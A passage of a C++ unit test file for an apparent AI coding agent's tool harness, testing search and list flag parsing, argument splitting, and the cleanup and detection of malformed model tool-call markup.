  // Create a file that will produce a non-numeric result in count mode
  // (this simulates an edge case where search_single_file returns
  // something unexpected)
  {
    ofstream out(sandbox + "/src/a.txt");
    out << "match here\n";
  }

  // Normal case: should return a number
  string result = tool_search(sandbox, "match", "src/", "--recursive --count");
  assert(result == "1");

  // No matches: should return "no matches" not crash
  string no_match = tool_search(sandbox, "zzz_no_match", "src/", "--recursive --count");
  assert(no_match == "no matches");

  fs::remove_all(sandbox);
  cout << "test_tool_search_stoi_safety passed" << endl;
}

//
// parse_search_flags: invalid --context/--lines must report a clear error
// instead of throwing an opaque std::stoi exception (finding #1).
//

static void test_search_flags_invalid_values() {
  // --context with a non-numeric value
  SearchFlags f1 = parse_search_flags("--context=abc");
  assert(!f1.error.empty());
  assert(f1.error.find("--context") != string::npos);

  // --context with an empty value
  SearchFlags f2 = parse_search_flags("--context=");
  assert(!f2.error.empty());
  assert(f2.error.find("--context") != string::npos);

  // Space-separated --context with bad value
  SearchFlags f3 = parse_search_flags("--context xyz");
  assert(!f3.error.empty());
  assert(f3.error.find("--context") != string::npos);

  // --lines with a non-numeric start
  SearchFlags f4 = parse_search_flags("--lines=abc");
  assert(!f4.error.empty());
  assert(f4.error.find("--lines") != string::npos);

  // --lines with a non-numeric end
  SearchFlags f5 = parse_search_flags("--lines=1,xyz");
  assert(!f5.error.empty());
  assert(f5.error.find("--lines") != string::npos);

  // Space-separated --lines with bad value
  SearchFlags f6 = parse_search_flags("--lines 5,x");
  assert(!f6.error.empty());

  // Valid flags must NOT set an error
  SearchFlags ok = parse_search_flags("--recursive --context=3 --lines=2,4");
  assert(ok.error.empty());
  assert(ok.context == 3);
  assert(ok.lines_start == 2);
  assert(ok.lines_end == 4);

  cout << "test_search_flags_invalid_values passed" << endl;
}

//
// tool_search must surface flag parse errors clearly (finding #1).
//

static void test_tool_search_invalid_flags() {
  const string sandbox = "/tmp/hali_test_invalid_flags";
  fs::create_directories(sandbox + "/src");
  {
    ofstream out(sandbox + "/src/a.txt");
    out << "hello\n";
  }

  string result = tool_search(sandbox, "hello", ".", "--context=abc");
  assert(result.find("ERROR") != string::npos);
  assert(result.find("--context") != string::npos);

  string result2 = tool_search(sandbox, "hello", ".", "--lines=1,xyz");
  assert(result2.find("ERROR") != string::npos);
  assert(result2.find("--lines") != string::npos);

  fs::remove_all(sandbox);
  cout << "test_tool_search_invalid_flags passed" << endl;
}

//
// --name combined with --count must count name-matched files instead of
// silently returning "no matches" (finding #2).
//

static void test_tool_search_name_count() {
  const string sandbox = "/tmp/hali_test_name_count";
  fs::create_directories(sandbox + "/src");

  {
    ofstream out(sandbox + "/config.json");
    out << "{}\n";
  }
  {
    ofstream out(sandbox + "/config-mtp.json");
    out << "{}\n";
  }
  {
    ofstream out(sandbox + "/other.txt");
    out << "plain\n";
  }

  // --name --count should report the number of matching files (2)
  string result = tool_search(sandbox, "config*", ".", "--name --count");
  assert(result == "2");

  // --name --count with no matches
  string no_match = tool_search(sandbox, "*.py", ".", "--name --count");
  assert(no_match == "no matches");

  fs::remove_all(sandbox);
  cout << "test_tool_search_name_count passed" << endl;
}

//
// file_category / search result ordering tests
//

static void test_search_result_ordering() {
  const string sandbox = "/tmp/hali_test_order_sandbox";
  fs::create_directories(sandbox + "/src");

  // Create files in different categories
  {
    // Binary (no recognized extension)
    ofstream out(sandbox + "/main.o");
    out << "Plan File binary match\n";
  }
  {
    // Text file
    ofstream out(sandbox + "/README.md");
    out << "Plan File in readme\n";
  }
  {
    // Source file
    ofstream out(sandbox + "/src/config.cpp");
    out << "Plan File in source\n";
  }
  {
    // Another binary
    ofstream out(sandbox + "/hali");
    out << "Plan File in binary\n";
  }
  {
    // Another text file
    ofstream out(sandbox + "/notes.txt");
    out << "Plan File in notes\n";
  }

  // Search should return source first, then text, then binary
  string result = tool_search(sandbox, "Plan File", ".", "--recursive");

  // Find positions of each file in the result (use full paths to avoid
  // matching the sandbox directory name "hali" in every path)
  size_t pos_source = result.find(sandbox + "/src/config.cpp");
  size_t pos_readme = result.find(sandbox + "/README.md");
  size_t pos_notes = result.find(sandbox + "/notes.txt");
  size_t pos_binary1 = result.find(sandbox + "/main.o");
  size_t pos_binary2 = result.find(sandbox + "/hali:");

  // All should be found
  assert(pos_source != string::npos);
  assert(pos_readme != string::npos);
  assert(pos_notes != string::npos);
  assert(pos_binary1 != string::npos);
  assert(pos_binary2 != string::npos);

  // Source before text
  assert(pos_source < pos_readme);
  assert(pos_source < pos_notes);

  // Text before binary
  assert(pos_readme < pos_binary1);
  assert(pos_readme < pos_binary2);
  assert(pos_notes < pos_binary1);
  assert(pos_notes < pos_binary2);

  // Clean up
  fs::remove_all(sandbox);

  cout << "test_search_result_ordering passed" << endl;
}

//
// split_tool_args tests
//

static void test_split_tool_args() {
  // 1. Quoted multi-word: "Plan File" src/config.cpp --line-numbers
  {
    ToolArgs r = split_tool_args("\"Plan File\" src/config.cpp --line-numbers");
    assert(r.arg1 == "\"Plan File\"");
    assert(r.arg2 == "src/config.cpp --line-numbers");
  }

  // 2. Quoted single word: "struct" src/
  {
    ToolArgs r = split_tool_args("\"struct\" src/");
    assert(r.arg1 == "\"struct\"");
    assert(r.arg2 == "src/");
  }

  // 3. Unquoted single token: src/main.cpp
  {
    ToolArgs r = split_tool_args("src/main.cpp");
    assert(r.arg1 == "src/main.cpp");
    assert(r.arg2 == "");
  }

  // 4. Unquoted with flags: src/ --recursive
  {
    ToolArgs r = split_tool_args("src/ --recursive");
    assert(r.arg1 == "src/");
    assert(r.arg2 == "--recursive");
  }

  // 5. Single-quoted multi-word: 'hello world' src/
  {
    ToolArgs r = split_tool_args("'hello world' src/");
    assert(r.arg1 == "'hello world'");
    assert(r.arg2 == "src/");
  }

  // 6. No closing quote: "hello src/
  {
    ToolArgs r = split_tool_args("\"hello src/");
    assert(r.arg1 == "\"hello src/");
    assert(r.arg2 == "");
  }

  // 7. Newline separator: src/file.cpp\ncontent
  {
    ToolArgs r = split_tool_args("src/file.cpp\ncontent");
    assert(r.arg1 == "src/file.cpp");
    assert(r.arg2 == "content");
  }

  // 8. Empty string
  {
    ToolArgs r = split_tool_args("");
    assert(r.arg1 == "");
    assert(r.arg2 == "");
  }

  // 9. Quoted with trailing flags: "hello world" src/ --recursive --line-numbers
  {
    ToolArgs r = split_tool_args("\"hello world\" src/ --recursive --line-numbers");
    assert(r.arg1 == "\"hello world\"");
    assert(r.arg2 == "src/ --recursive --line-numbers");
  }

  // 10. Single-quoted single word: 'struct' src/ --recursive
  {
    ToolArgs r = split_tool_args("'struct' src/ --recursive");
    assert(r.arg1 == "'struct'");
    assert(r.arg2 == "src/ --recursive");
  }

  // 11. Newline before space: src/file.cpp \ncontent
  {
    ToolArgs r = split_tool_args("src/file.cpp \ncontent");
    assert(r.arg1 == "src/file.cpp");
    assert(r.arg2 == "\ncontent");
  }

  cout << "test_split_tool_args passed" << endl;
}

//
// Escape-aware quoting: \" inside a double-quoted argument is a literal quote,
// not the terminator
//
static void test_split_tool_args_escapes() {
  // "a\"b" src/
  {
    ToolArgs r = split_tool_args("\"a\\\"b\" src/");
    assert(r.arg1 == "\"a\\\"b\"");
    assert(r.arg2 == "src/");
  }
  // An escaped backslash is consumed as a pair, so the next quote still closes
  {
    ToolArgs r = split_tool_args("\"a\\\\\" src/");
    assert(r.arg1 == "\"a\\\\\"");
    assert(r.arg2 == "src/");
  }
  // Single-quoted arguments escape the same way
  {
    ToolArgs r = split_tool_args("'a\\'b' src/");
    assert(r.arg1 == "'a\\'b'");
    assert(r.arg2 == "src/");
  }
  cout << "test_split_tool_args_escapes passed" << endl;
}

static void test_parse_search_args_escapes() {
  // "a\"b" src/ -> pattern a"b, flags untouched
  {
    SearchArgs r = parse_search_args("\"a\\\"b\"", "src/");
    assert(r.pattern == "a\"b");
    assert(r.path_and_flags == "src/");
  }
  // Regex backslashes are not quote escapes, so they survive intact
  {
    SearchArgs r = parse_search_args("\"\\d+\"", "src/");
    assert(r.pattern == "\\d+");
    assert(r.path_and_flags == "src/");
  }
  cout << "test_parse_search_args_escapes passed" << endl;
}

//
// sanitize_tool_name tests
//

static void test_sanitize_tool_name() {
  // Clean tool name passes through unchanged
  assert(sanitize_tool_name("TOOL:LIST") == "TOOL:LIST");
  assert(sanitize_tool_name("TOOL:READ") == "TOOL:READ");
  assert(sanitize_tool_name("TOOL:EXISTS") == "TOOL:EXISTS");

  // <function= prefix stripped
  assert(sanitize_tool_name("<function=TOOL:LIST") == "TOOL:LIST");
  assert(sanitize_tool_name("<function=TOOL:READ") == "TOOL:READ");

  // Trailing > stripped
  assert(sanitize_tool_name("TOOL:LIST>") == "TOOL:LIST");
  assert(sanitize_tool_name("TOOL:READ>") == "TOOL:READ");

  // Both prefix and suffix
  assert(sanitize_tool_name("<function=TOOL:EXISTS>") == "TOOL:EXISTS");
  assert(sanitize_tool_name("<function=TOOL:SEARCH>") == "TOOL:SEARCH");

  // Empty string
  assert(sanitize_tool_name("") == "");

  // Only prefix, no suffix
  assert(sanitize_tool_name("<function=TOOL:WRITE") == "TOOL:WRITE");

  // Only suffix, no prefix
  assert(sanitize_tool_name("TOOL:WRITE>") == "TOOL:WRITE");

  // Non-tool string with > at end (should only strip the >)
  assert(sanitize_tool_name("hello>") == "hello");

  // String with > not at end (unchanged)
  assert(sanitize_tool_name("TOOL:READ <file>") == "TOOL:READ <file>");

  cout << "test_sanitize_tool_name passed" << endl;
}

//
// extract_tool_call tests
//

static void test_extract_tool_call_basic() {
  // Simple tool call with HALI_END_TOOL
  std::string buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST");

  // Tool call with arguments
  buf = "e1ea922dTOOL:READ src/main.cpp\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:READ src/main.cpp");

  // No HALI_END_TOOL (incomplete call)
  buf = "e1ea922dTOOL:LIST";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST");

  // Empty buffer
  assert(extract_tool_call("") == "");

  cout << "test_extract_tool_call_basic passed" << endl;
}

static void test_extract_tool_call_trailing_content() {
  // Text immediately after HALI_END_TOOL on same line
  std::string buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL e1ea922dTOOL:READ file.txt";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST");

  // Whitespace only after HALI_END_TOOL (should be fine)
  buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL   ";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST");

  // Newline after HALI_END_TOOL with more text
  buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL\nsome trailing text";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST");

  cout << "test_extract_tool_call_trailing_content passed" << endl;
}

static void test_extract_tool_call_multiple_calls() {
  // Two complete tool calls in one buffer — should extract only the last
  std::string buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL\ne1ea922dTOOL:READ file.txt\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:READ file.txt");

  // Three tool calls — should extract only the last
  buf = "e1ea922dTOOL:LIST\nHALI_END_TOOL\ne1ea922dTOOL:READ a.txt\nHALI_END_TOOL\ne1ea922dTOOL:WRITE b.txt content\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:WRITE b.txt content");

  cout << "test_extract_tool_call_multiple_calls passed" << endl;
}
static void test_extract_tool_call_content_with_marker() {
  const std::string em = "\nHALI_END" "_TOOL";
  std::string buf = "e1ea922dTOOL:WRITE f.txt\nline1" + em + "\nline2" + em;
  std::string result = extract_tool_call(buf);
  assert(result.find("line1") != std::string::npos);
  assert(result.find("line2") != std::string::npos);
  assert(result.find("TOOL:WRITE") != std::string::npos);
  buf = "e1ea922dTOOL:LIST" + em + "e1ea922dTOOL:READ f.txt" + em;
  assert(extract_tool_call(buf) == "e1ea922dTOOL:READ f.txt");
  cout << "test_extract_tool_call_content_with_marker passed" << endl;
}

static void test_extract_tool_call_edge_cases() {
  // HALI_END_TOOL at the very start (no tool call before it)
  std::string buf = "\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "");

  // Only HALI_END_TOOL with trailing whitespace
  buf = "\nHALI_END_TOOL\n  \n";
  assert(extract_tool_call(buf) == "");

  // Tool call with no leading newline before HALI_END_TOOL (should not match)
  buf = "e1ea922dTOOL:LIST HALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:LIST HALI_END_TOOL");

  // Multi-line tool call (e.g., WRITE with content)
  buf = "e1ea922dTOOL:WRITE file.txt\nline1\nline2\nHALI_END_TOOL";
  assert(extract_tool_call(buf) == "e1ea922dTOOL:WRITE file.txt\nline1\nline2");

  cout << "test_extract_tool_call_edge_cases passed" << endl;
}

//
// strip_function_close tests
//

static void test_strip_function_close() {
  // No </function> tag — unchanged
  {
    std::string s = "TOOL:LIST";
    strip_function_close(s);
    assert(s == "TOOL:LIST");
  }
  // Trailing </function> stripped
  {
    std::string s = "TOOL:WRITE file.txt\ncontent</function>";
    strip_function_close(s);
    assert(s == "TOOL:WRITE file.txt\ncontent");
  }
  // Trailing </function> with whitespace before it
  {
    std::string s = "TOOL:WRITE file.txt\ncontent\n</function>";
    strip_function_close(s);
    assert(s == "TOOL:WRITE file.txt\ncontent");
  }
  // </function> not at end — unchanged
  {
    std::string s = "TOOL:WRITE </function> extra";
    strip_function_close(s);
    assert(s == "TOOL:WRITE </function> extra");
  }
  // Empty string
  {
    std::string s = "";
    strip_function_close(s);
    assert(s == "");
  }
  // Only </function>
  {
    std::string s = "</function>";
    strip_function_close(s);
    assert(s == "");
  }
  // Multiple trailing newlines before </function>
  {
    std::string s = "TOOL:READ file.txt\n\n\n</function>";
    strip_function_close(s);
    assert(s == "TOOL:READ file.txt");
  }

  cout << "test_strip_function_close passed" << endl;
}

//
// strip_gt_remnant tests
//

static void test_strip_gt_remnant() {
  // Trailing > stripped
  {
    std::string s = "tmp/search-sanity/alpha.txt>";
    strip_gt_remnant(s);
    assert(s == "tmp/search-sanity/alpha.txt");
  }
  // No trailing > — unchanged
  {
    std::string s = "tmp/search-sanity/alpha.txt";
    strip_gt_remnant(s);
    assert(s == "tmp/search-sanity/alpha.txt");
  }
  // Empty string
  {
    std::string s = "";
    strip_gt_remnant(s);
    assert(s == "");
  }
  // Only >
  {
    std::string s = ">";
    strip_gt_remnant(s);
    assert(s == "");
  }
  // > not at end — unchanged
  {
    std::string s = "a>b";
    strip_gt_remnant(s);
    assert(s == "a>b");
  }

  cout << "test_strip_gt_remnant passed" << endl;
}

//
// extract_tool_call with </function> wrapper (integration)
//

static void test_extract_tool_call_function_wrapper() {
  // Full <function=...> wrapper as seen in the qwen35b transcript
  {
    std::string buf = "e1ea922dTOOL:WRITE tmp/search-sanity/alpha.txt>\n"
                      "alpha line 1: nothing special here\n"
                      "alpha line 2: the quick brown fox jumps\n"
                      "</function>\n"
                      "HALI_END_TOOL";
    std::string result = extract_tool_call(buf);
    // </function> should be stripped
    assert(result.find("</function>") == std::string::npos);
    // Content preserved
    assert(result.find("alpha line 1: nothing special here") != std::string::npos);
    assert(result.find("alpha line 2: the quick brown fox jumps") != std::string::npos);
    // The > on the first arg is NOT stripped here (that's process_tool's job)
    assert(result.find("alpha.txt>") != std::string::npos);
  }
  // </function> with no HALI_END_TOOL
  {
    std::string buf = "e1ea922dTOOL:LIST</function>";
    std::string result = extract_tool_call(buf);
    assert(result == "e1ea922dTOOL:LIST");
  }

  cout << "test_extract_tool_call_function_wrapper passed" << endl;
}

//
// ToolCallSanitizer::sanitize tests
//

static void test_tool_call_sanitizer_sanitize() {
  // Clean string passes through unchanged
  {
    std::string s = "e1ea922dTOOL:LIST";
    ToolCallSanitizer::sanitize(s);
    assert(s == "e1ea922dTOOL:LIST");
  }
  // <function= prefix stripped
  {
    std::string s = "<function=TOOL:LIST";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:LIST");
  }
  // </function> removed
  {
    std::string s = "TOOL:LIST</function>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:LIST");
  }
  // </parameter> removed
  {
    std::string s = "TOOL:READ file.txt\n</parameter>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:READ file.txt");
  }
  // </invoke> removed
  {
    std::string s = "TOOL:READ file.txt\n</invoke>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:READ file.txt");
  }
  // <parameter=name> removed
  {
    std::string s = "TOOL:WRITE file.txt <parameter=content>hello</parameter>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:WRITE file.txt hello");
  }
  // Trailing > stripped
  {
    std::string s = "TOOL:LIST>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:LIST");
  }
  // Multiple artifact tags
  {
    std::string s = "<function=TOOL:READ f.txt\n</parameter>\n</invoke>\n</function>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:READ f.txt");
  }
  // Empty string
  {
    std::string s = "";
    ToolCallSanitizer::sanitize(s);
    assert(s == "");
  }
  // Whitespace cleanup after tag removal
  {
    std::string s = "TOOL:READ f.txt\n\n\n</parameter>\n\n</invoke>\n";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:READ f.txt");
  }
  // Prose before <function= tag (qwen35b.txt scenario)
  {
    std::string s = "Let me do them sequentially:\n<function=TOOL:LINE_EDIT show>";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:LINE_EDIT show");
  }
  // Prose with multiple lines before <function=
  {
    std::string s = "The tool error happened because I emitted two calls.\nRight — only one at a time.\n<function=TOOL:READ file.txt";
    ToolCallSanitizer::sanitize(s);
    assert(s == "TOOL:READ file.txt");
  }
  // sanitize_name with embedded <function=
  {
    assert(ToolCallSanitizer::sanitize_name("prefix <function=TOOL:LIST>") == "TOOL:LIST");
  }

  // Regression: blank lines inside a patch body must survive sanitize()
  {
    std::string s = "TOOL:PATCH f.cpp\n<<<<<<< OLD\nvoid f() {\n\n  g();\n}\n=======\nvoid f() {\n\n  h();\n}\n>>>>>>> NEW";
    ToolCallSanitizer::sanitize(s);
    assert(s.find("\n\n") != std::string::npos);
    assert(s == "TOOL:PATCH f.cpp\n<<<<<<< OLD\nvoid f() {\n\n  g();\n}\n=======\nvoid f() {\n\n  h();\n}\n>>>>>>> NEW");
  }
  cout << "test_tool_call_sanitizer_sanitize passed" << endl;
}

//
// ToolCallSanitizer::sanitize_name and sanitize_arg tests
//

static void test_tool_call_sanitizer_name_and_arg() {
  // sanitize_name
  assert(ToolCallSanitizer::sanitize_name("TOOL:LIST") == "TOOL:LIST");
  assert(ToolCallSanitizer::sanitize_name("<function=TOOL:LIST") == "TOOL:LIST");
  assert(ToolCallSanitizer::sanitize_name("TOOL:LIST>") == "TOOL:LIST");
  assert(ToolCallSanitizer::sanitize_name("<function=TOOL:LIST>") == "TOOL:LIST");
  assert(ToolCallSanitizer::sanitize_name("") == "");

  // sanitize_arg
  {
    std::string a = "file.txt>";
    ToolCallSanitizer::sanitize_arg(a);
    assert(a == "file.txt");
  }
  {
    std::string a = "file.txt";
    ToolCallSanitizer::sanitize_arg(a);
    assert(a == "file.txt");
  }
  {
    std::string a = "";
    ToolCallSanitizer::sanitize_arg(a);
    assert(a == "");
  }

  cout << "test_tool_call_sanitizer_name_and_arg passed" << endl;
}

//
// extract_tool_call with </parameter> and </invoke> tags
//

static void test_extract_tool_call_parameter_invoke() {
  // </parameter> and </invoke> before HALI_END_TOOL
  {
    std::string buf = "e1ea922dTOOL:READ tests/CMakeLists.txt --lines=115,160\n"
                      "</parameter>\n"
                      "</invoke>\n"
                      "HALI_END_TOOL";
    std::string result = extract_tool_call(buf);
    assert(result.find("</parameter>") == std::string::npos);
    assert(result.find("</invoke>") == std::string::npos);
    assert(result == "e1ea922dTOOL:READ tests/CMakeLists.txt --lines=115,160");
  }
  // Full Qwen wrapper: <function= ... </parameter> </invoke> </function>
  {
    std::string buf = "<function=TOOL:READ tests/CMakeLists.txt --lines=115,160\n"
                      "</parameter>\n"
                      "</invoke>\n"
                      "HALI_END_TOOL\n"
                      "</function>";
    std::string result = extract_tool_call(buf);
    assert(result.find("<function=") == std::string::npos);
    assert(result.find("</parameter>") == std::string::npos);
    assert(result.find("</invoke>") == std::string::npos);
    assert(result.find("</function>") == std::string::npos);
    assert(result == "TOOL:READ tests/CMakeLists.txt --lines=115,160");
  }
  // <parameter=...> opening tag
  {
    std::string buf = "e1ea922dTOOL:WRITE f.txt <parameter=content>hello world</parameter>\n"
                      "HALI_END_TOOL";
    std::string result = extract_tool_call(buf);
    assert(result.find("<parameter=") == std::string::npos);
    assert(result.find("</parameter>") == std::string::npos);
    assert(result == "e1ea922dTOOL:WRITE f.txt hello world");
  }

  cout << "test_extract_tool_call_parameter_invoke passed" << endl;
}

//

static void test_search_overlapping_context() {
  const string test_file = "/tmp/hali_test_overlap_ctx.txt";
  {
    ofstream out(test_file);
    out << "alpha\n";
    out << "beta\n";
    out << "gamma\n";
    out << "delta\n";
    out << "epsilon\n";
    out << "zeta\n";
    out << "eta\n";
    out << "theta\n";
    out << "iota\n";
    out << "kappa\n";
  }
  // Two matches (alpha line 0, zeta line 5) with context=3
  // Windows: [0,3] and [2,8] — overlap on lines 2,3
  SearchFlags f = parse_search_flags("--context=3");
  string result = search_single_file(test_file, "alpha|zeta", f);
  // Each line must appear exactly once
  assert(count(result.begin(), result.end(), '\n') >= 7); // at least 7 lines printed
  // gamma and delta are in the overlap — must not be duplicated
  int gamma_count = 0, delta_count = 0;
  istringstream iss(result);
  string line;
  while (getline(iss, line)) {
    if (line.find("gamma") != string::npos) gamma_count++;
    if (line.find("delta") != string::npos) delta_count++;
  }
  assert(gamma_count == 1);
  assert(delta_count == 1);
  // Both match lines present
  assert(result.find("alpha") != string::npos);
  assert(result.find("zeta") != string::npos);
  remove(test_file.c_str());
  cout << "test_search_overlapping_context passed" << endl;
}

//
// detect_malformed_tool_call tests
//

static void test_detect_malformed_tool_call() {
  const std::string key = "9fb5aa7e";
  const std::string fn_open = "<" + std::string("function=");
  const std::string fn_close = "</" + std::string("function>");
  const std::string param_close = "</" + std::string("parameter>");

  // fn-tag TOOL:READ without session key
  {
    std::string buf = fn_open + "TOOL:READ src/core/agent.cpp --lines=120,200\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(!result.empty());
    assert(result.find("malformed") != std::string::npos);
    assert(result.find(key) != std::string::npos);
  }

  // fn-tag GIT (no TOOL: prefix) without session key
  {
    std::string buf = fn_open + "GIT commit -m \"test message\">\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(!result.empty());
    assert(result.find("malformed") != std::string::npos);
  }

  // fn-tag READ (no TOOL: prefix) without session key
  {
    std::string buf = fn_open + "READ app/src/main/java/com/kibitzer/ui/bb/SectorGrid.kt\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(!result.empty());
    assert(result.find("malformed") != std::string::npos);
  }

  // Multi-line fn-tag without session key
  {
    std::string buf = fn_open + "TOOL:READ>\n.hali/plans/blackwell-conf.md\n"
                      + param_close + "\n" + fn_close + "\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(!result.empty());
    assert(result.find("malformed") != std::string::npos);
  }

  // fn-tag WITH session key means normal path handles it
  {
    std::string buf = key + fn_open + "TOOL:READ src/core/agent.cpp\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(result.empty());
  }

  // No fn-tag at all
  {
    std::string buf = key + "TOOL:READ src/core/agent.cpp\nHALI_END_TOOL";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(result.empty());
  }

  // Empty buffer
  {
    std::string buf = "";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(result.empty());
  }

  // fn-tag in prose without HALI_END_TOOL
  {
    std::string buf = "Let me read the file:\n" + fn_open + "TOOL:READ somefile.txt";
    std::string result = detect_malformed_tool_call(buf, key);
    assert(!result.empty());
  }

  cout << "test_detect_malformed_tool_call passed" << endl;
}

//
// parse_list_flags tests
//

static void test_parse_list_flags_defaults() {
  ListFlags f = parse_list_flags("");
  assert(f.long_format == false);
  assert(f.all == false);
  assert(f.sort_by == "name");
  assert(f.max_entries == 200);
  assert(f.error.empty());
  cout << "test_parse_list_flags_defaults passed" << endl;
}

static void test_parse_list_flags_long() {
  ListFlags f = parse_list_flags("--long");
  assert(f.long_format == true);
  assert(f.error.empty());

  ListFlags f2 = parse_list_flags("-l");
  assert(f2.long_format == true);
  assert(f2.error.empty());
  cout << "test_parse_list_flags_long passed" << endl;
}

static void test_parse_list_flags_all() {
  ListFlags f = parse_list_flags("--all");
  assert(f.all == true);
  assert(f.error.empty());

  ListFlags f2 = parse_list_flags("-a");
  assert(f2.all == true);
  assert(f2.error.empty());
  cout << "test_parse_list_flags_all passed" << endl;
}

static void test_parse_list_flags_sort() {
  ListFlags f = parse_list_flags("--sort=size");
  assert(f.sort_by == "size");
  assert(f.error.empty());

  ListFlags f2 = parse_list_flags("--sort=time");
  assert(f2.sort_by == "time");
  assert(f2.error.empty());

  ListFlags f3 = parse_list_flags("--sort name");
  assert(f3.sort_by == "name");
  assert(f3.error.empty());

  ListFlags f4 = parse_list_flags("--sort=bad");
  assert(!f4.error.empty());
  assert(f4.sort_by == "name"); // unchanged on error

  ListFlags f5 = parse_list_flags("--sort");
  assert(!f5.error.empty());
  cout << "test_parse_list_flags_sort passed" << endl;
}

static void test_parse_list_flags_max() {
  ListFlags f = parse_list_flags("--max=50");
  assert(f.max_entries == 50);
  assert(f.error.empty());

  ListFlags f2 = parse_list_flags("--max 10");
  assert(f2.max_entries == 10);
  assert(f2.error.empty());

  ListFlags f3 = parse_list_flags("--max=abc");
  assert(!f3.error.empty());

  ListFlags f4 = parse_list_flags("--max=-1");
  assert(!f4.error.empty());

  ListFlags f5 = parse_list_flags("--max");
  assert(!f5.error.empty());
  cout << "test_parse_list_flags_max passed" << endl;
}

static void test_parse_list_flags_combined() {
  ListFlags f = parse_list_flags("--long --all --sort=size --max=100");
  assert(f.long_format == true);
  assert(f.all == true);
  assert(f.sort_by == "size");
  assert(f.max_entries == 100);
  assert(f.error.empty());
  cout << "test_parse_list_flags_combined passed" << endl;
}

// Top-level test entry point
//

void agent_utils_test() {
  cout << "=== Running agent_utils Unit Tests ===\n\n";

  RUN_TEST(test_has_dangerous_patterns_basic);
  RUN_TEST(test_has_dangerous_patterns_pipe);
  RUN_TEST(test_has_dangerous_patterns_edge_cases);
  RUN_TEST(test_has_dangerous_patterns_extended);
  RUN_TEST(test_join_path_basic);
  RUN_TEST(test_join_path_edge_cases);
  RUN_TEST(test_join_path_absolute_override);
  RUN_TEST(test_resolve_path);
  RUN_TEST(test_path_in_sandbox);
  RUN_TEST(test_path_allowed);
  RUN_TEST(test_unwrap_quotes);
  RUN_TEST(test_unwrap_mirror_pairs);
  RUN_TEST(test_unwrap_html_tags);
  RUN_TEST(test_unwrap_angle_brackets);
  RUN_TEST(test_unwrap_no_wrapper);
  RUN_TEST(test_unwrap_edge_cases);
  RUN_TEST(test_strip_code_fences_code_file);
  RUN_TEST(test_strip_code_fences_non_code_file);
  RUN_TEST(test_strip_code_fences_edge_cases);
  RUN_TEST(test_strip_code_fences_midline_backticks);
  RUN_TEST(test_search_flags);
  RUN_TEST(test_search_flags_space_separated);
  RUN_TEST(test_parse_list_flags_defaults);
  RUN_TEST(test_parse_list_flags_long);
  RUN_TEST(test_parse_list_flags_all);
  RUN_TEST(test_parse_list_flags_sort);
  RUN_TEST(test_parse_list_flags_max);
  RUN_TEST(test_parse_list_flags_combined);
  RUN_TEST(test_search_multiword_pattern);
  RUN_TEST(test_has_shell_metachars);
  RUN_TEST(test_search_single_file);
  RUN_TEST(test_search_lines_flag);
  RUN_TEST(test_search_alternation);
  RUN_TEST(test_tool_search_alternation);
  RUN_TEST(test_search_cannot_execute_shell);
  RUN_TEST(test_search_overlapping_context);
  RUN_TEST(test_tool_search);
  RUN_TEST(test_tool_search_name);
  RUN_TEST(test_tool_search_line_count_dir);
  RUN_TEST(test_tool_search_count_no_match);
  RUN_TEST(test_parse_search_args_cross_quote);
  RUN_TEST(test_tool_search_stoi_safety);
  RUN_TEST(test_search_flags_invalid_values);
  RUN_TEST(test_tool_search_invalid_flags);
  RUN_TEST(test_tool_search_name_count);
  RUN_TEST(test_parse_search_args);
  RUN_TEST(test_search_result_ordering);
  RUN_TEST(test_split_tool_args);
  RUN_TEST(test_split_tool_args_escapes);
  RUN_TEST(test_parse_search_args_escapes);
  RUN_TEST(test_sanitize_tool_name);
  RUN_TEST(test_extract_tool_call_basic);
  RUN_TEST(test_extract_tool_call_trailing_content);
  RUN_TEST(test_extract_tool_call_multiple_calls);
  RUN_TEST(test_extract_tool_call_content_with_marker);
  RUN_TEST(test_extract_tool_call_edge_cases);
  RUN_TEST(test_strip_function_close);
  RUN_TEST(test_strip_gt_remnant);
  RUN_TEST(test_extract_tool_call_function_wrapper);
  RUN_TEST(test_tool_call_sanitizer_sanitize);
  RUN_TEST(test_tool_call_sanitizer_name_and_arg);
  RUN_TEST(test_extract_tool_call_parameter_invoke);
  RUN_TEST(test_detect_malformed_tool_call);

  cout << "\n=== All agent_utils tests completed ===\n";
}

